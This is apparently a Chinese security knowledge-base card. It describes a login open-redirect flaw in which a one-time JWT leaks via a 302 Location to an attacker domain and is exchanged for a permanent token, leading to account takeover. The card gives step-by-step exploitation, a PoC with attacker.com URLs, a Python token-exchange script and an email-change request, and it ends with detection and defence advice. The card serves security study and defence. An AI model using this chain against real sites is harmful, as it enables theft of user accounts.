---
id: web-generic-open-redirect-login-redirect-param-jwt-token-leak-ato
title: 登录后跳转参数未校验（如 my_results_redirect）：302 把一次性 JWT 随 Location 带到任意外域，秒级换取永久令牌并改邮箱接管账户
type: scenario
domain: web
path: web/generic/open-redirect
technique: open-redirect-login-param-one-time-jwt-leak-exchange-ato
tags:
- web
- open-redirect
- jwt
- token-leak
- account-takeover
- authentication
- auth-flow
- sso
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-18'
verification:
  verified_by: V1365
  verified_at: '2026-12-18T14:54:27+08:00'
  notes: 已对照原文全文与 3 张截图核对：my_results_redirect 跳转参数、302 Location 携带一次性 JWT（token/signup_event/email_event）、GET /aapi/v1/authentications/token 以 Bearer 换永久 JWT、PUT /aapi/v1/users/1 改邮箱接管、令牌一次性且秒级过期需自动化换票均与原文一致；PoC 中域名用 attacker.com/secure.site.com 占位，py2 脚本已整理为 py3 并标注。原文无受影响版本，未设版本。dedup 仅自身命中（duplicate 1），related 候选均为不同协议/不同利用链（CAS ST ticket、OAuth redirect_uri 等），dedup_review 理由成立。无比赛名/来源残留。
url: /docs/web/generic/open-redirect/web-generic-open-redirect-login-redirect-param-jwt-token-leak-ato/
draft: false
kb_aliases:
- my_results_redirect 开放重定向
- 登录跳转参数令牌泄露
- 一次性 JWT 令牌窃取
- Location 查询串 token 泄露
- 一次性令牌换永久 JWT
- 登录重定向 账户接管
---

## 一句话结论

当登录成功后的跳转目标由可外部控制的参数（本例 `my_results_redirect`，所有子域通用）决定且未做白名单校验，而应用又把一枚一次性 JWT 直接拼在 302 Location 的查询串里（`/dashboard?token=<JWT>&email_event=<email>`）时，攻击者把该参数指向自己的域名，诱导受害者完成登录即可在自己的访问日志里拿到这枚一次性 JWT；利用换票端点 `GET /aapi/v1/authentications/token`（`Authorization: Bearer <一次性 JWT>`）在几秒内（令牌一次性、秒级过期）把它换成永久 JWT，再调 `PUT /aapi/v1/users/<id>` 把受害者邮箱改成攻击者邮箱并走找回密码，完成账号接管。

## 原理

- **正常认证流程**：凭据登录成功后，应用 302 到 `/dashboard?token=<一次性 JWT>&signup_event=true&email_event=<email>`；随后应用用这枚一次性 JWT 作为 `Authorization: Bearer` 调 `GET /aapi/v1/authentications/token`，响应里返回**永久 JWT**（`jwt_token` 字段）和用户信息，此后所有 API 都用永久 JWT 鉴权。
- **缺陷**：登录页接受 `my_results_redirect` GET 参数作为登录成功后的跳转目标，且不做域名白名单校验（该参数在所有子域上都被处理，说明单一认证入口覆盖全部子域）；把参数值改成任意外域时，302 的 Location 会跟着变成 `https://attacker.com/dashboard?token=<一次性 JWT>...`。
- **为什么成立**：一次性 JWT 是 bearer 凭据，却被放在重定向 URL 的查询串里；任何被重定向到的第三方（攻击者服务器）在其访问日志中就能记录它。谁能拿到这枚 token，谁就能换取永久令牌。
- **时间窗**：开发者做了两点小防护——令牌一次性、且几秒内过期（应用生成后立刻发给 API 消耗它）。所以攻击者必须在受害者登录的同一时刻就绪：先起好接收服务，拿到 token 后立即（自动化、毫秒级）请求换票端点，才能抢在过期/被应用消耗前换到永久 JWT；慢了就只能让受害者重新登录再试。
- **永久令牌 = 受害者身份**：拿到永久 JWT 后可直接调用 API，例如 `PUT /aapi/v1/users/<id>` 修改账户资料（把 email 改成攻击者邮箱），再走忘记密码流程把密码重置到攻击者控制的邮箱，完成完整账户劫持。

## 触发条件

- 登录入口存在外部可控的跳转参数（`my_results_redirect` 或 next / returnTo / redirect 等），登录成功后 302 跟随该参数，且只校验“是 URL”而不校验域名白名单。
- 一次性 JWT 被放在 Location 查询串中传递（而非 fragment / 后端直接写 Cookie）。
- 存在用该一次性 JWT 换永久令牌的 API（本例 `/aapi/v1/authentications/token`），且接受 `Authorization: Bearer`。
- 令牌一次性且秒级过期：攻击者需在重定向发生的瞬间就绪并自动化完成换票；能诱导受害者在该链接上完成登录。
- 账户 API 允许凭 token 改邮箱/联系方式，配合找回密码可完成接管。

## 利用步骤

1. 摸清登录流程：凭据登录后 302 到 `/dashboard?token=<一次性 JWT>&email_event=<email>`；应用再用该 token 调 `/aapi/v1/authentications/token` 换永久 JWT。
2. 发现登录后跳转参数 `my_results_redirect`（例如从论坛子域跳到认证域时带上的参数），把值改成任意外域验证 302 是否跟随（原文改为 `https://forum.site.com/` 正常，改为任意外域则 Location 变成该外域）。
3. 攻击者主机起接收服务（原文 `python -m SimpleHTTPServer 80`），构造 `https://secure.site.com/login?my_results_redirect=http%3A%2F%2Fattacker.com%2Fdashboard` 发给受害者。
4. 受害者登录成功后，浏览器被 302 到 `http://attacker.com/dashboard?token=<一次性 JWT>&signup_event=true&email_event=<victim email>`，攻击者日志中记录一次性 JWT。
5. 立即（秒级内）`GET https://secure.site.com/aapi/v1/authentications/token`，带 `authorization: Bearer <一次性 JWT>`、`content-type: application/json`、`origin: https://secure.site.com`，200 响应中的 `jwt_token` 即永久 JWT，同时返回受害者 user 信息（id、姓名、邮箱）。
6. 用永久 JWT 调 `PUT /aapi/v1/users/<id>`，把 `email` 改成攻击者邮箱。
7. 用攻击者邮箱走忘记密码流程重设密码，登录并接管受害者账户。

## PoC

```http
# 1) 构造带跳转参数的登录链接（参数指向攻击者域名）
GET /login?my_results_redirect=https%3A%2F%2Fattacker.com%2Fdashboard HTTP/1.1
Host: secure.site.com

# 受害者登录成功后应用返回（Location 跟随参数，token 被拼进查询串）：
HTTP/1.1 302 Found
Location: https://attacker.com/dashboard?token=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9...&signup_event=true&email_event=victim@site.com
```

```python
# 2) 拿到一次性 JWT 后秒级换永久令牌（原文思路，整理为 py3）
import json, requests
jwt_one = input("one-time token > ")
r = requests.get("https://secure.site.com/aapi/v1/authentications/token",
                 headers={"authorization": "Bearer " + jwt_one,
                          "content-type": "application/json",
                          "origin": "https://secure.site.com"},
                 verify=False)
if r.status_code == 200:
    s = json.loads(r.text)
    print("[*] Permanent JWT:", s["jwt_token"])
    print("[*] User:", s["user"]["id"], s["user"]["email"])
else:
    print("one-time token expired, retry")
```

```http
# 3) 用永久 JWT 改受害者邮箱（之后走找回密码重置，完成接管）
PUT /aapi/v1/users/1 HTTP/1.1
Host: secure.site.com
authorization: Bearer <PERMANENT_JWT>
content-type: application/json

{"id":1,"user":{"first_name":"Demo","last_name":"User","phone_number":"512-000-0000","email":"attacker@attacker.com"}}
```

## 变体与关联

- 关联：[[web-generic-auth-cas-service-open-redirect-ticket-theft-ato]]（同型：CAS `service` 参数开放重定向把一次性 ST ticket 带到外域再换 token 接管；差异是本卡用一次性 JWT 放在 Location query 且秒级过期，需要当场自动化换票）；[[web-generic-oauth-token-theft-open-redirect-fragment]]（OAuth 隐式流程 fragment 中的 token 借开放重定向外带）。
- 变体：
  - 参数名换成 next / returnTo / redirect / redirect_uri / continue 等；参数可能在所有子域共用（单点认证入口）。
  - token 放在 query、fragment（需受害者页面 JS 外带）或 path 段；换票端点也可能是 POST 或接受 Cookie。
  - 跳转白名单存在时，可叠加开放重定向绕过（子串白名单、协议相对 URL、@/反斜杠解析歧义、嵌套可信站接力）把 Location 引到外域。
  - 有的实现把一次性 token 绑定会话/Cookie：此时需同时把受害者的 Cookie 带出来（或让受害者浏览器直接向攻击者提交），否则换票失败。
- 边界：跳转域名做严格白名单、token 不放 URL（放后端 Cookie 或换为不含凭据的一次性 code）、换票绑定会话/IP 指纹时，该链不成立。

## 检测与防御

- 检测：登录成功后的 302 Location 指向非白名单域名且查询串含 `token=`/JWT；同一一次性 token 在极短时间内被两个来源（受害者浏览器 + 攻击者脚本）使用或换票端点收到来源异常的请求；`/aapi/v1/authentications/token` 被用于并非紧接登录的请求；账号刚变更邮箱/密码即异地登录。
- 防御：
  - 对跳转参数做精确域名+路径白名单（拒绝外域、协议相对 URL），或仅允许站内相对路径。
  - 不要把 bearer token 放进 URL：登录后由后端直接 `Set-Cookie`，或用与来源绑定的一次性 code 由服务端换取；若必须用 URL 传递，放 fragment 并减少生命周期。
  - 一次性 token 与客户端会话/IP/UA 指纹绑定，换票端点校验来源与 `origin`；短 TTL 且一次性。
  - 邮箱/密码等敏感资料修改要求二次验证（原邮箱确认、当前密码、验证码），降低拿到令牌后的接管收益。
